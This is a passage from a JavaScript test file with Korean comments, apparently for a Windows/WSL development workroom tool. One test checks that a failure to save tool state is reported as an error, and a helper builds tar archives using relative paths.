test('개발 도구 상태를 못 남기면 성공이라 하지 않음(세라 카운슬 2회차)', async () => {
  const local = tmp(); const w = fakeWsl();
  assert.ok((await createWorkroom({ local, exec: w.exec, fetch: okFetch, platform: 'win32', image }).create()).ok);
  const exec = (file, args, o, cb) => String(args.at(-1)).includes('nodejs.org') ? cb(null, Buffer.from('__DEV node=v22.1.0 npm=10.0.0 py=3.12.3\n', 'utf16le'), Buffer.alloc(0)) : w.exec(file, args, o, cb);
  let n = 0;
  const io = { ...fs, writeFileSync: (p, ...a) => { if (String(p).endsWith('state.json') && ++n >= 1) throw Object.assign(new Error('EPERM'), { code: 'EPERM' }); return fs.writeFileSync(p, ...a); } };
  assert.strictEqual((await createWorkroom({ local, io, exec, platform: 'win32', image }).devtools()).error, 'WORKROOM_STATE');
});

// tar 만들기: 윈도의 Git tar는 'C:'를 원격 컴퓨터로 읽어서, 드라이브 글자가 안 들어가게 상대 경로로
function mkTar(file, src) { const p = require('node:path'), d = p.dirname(file); require('node:child_process').execFileSync('tar', ['-cf', p.basename(file), '-C', p.relative(d, src).replace(/\\/g, '/'), '.'], { cwd: d }); }
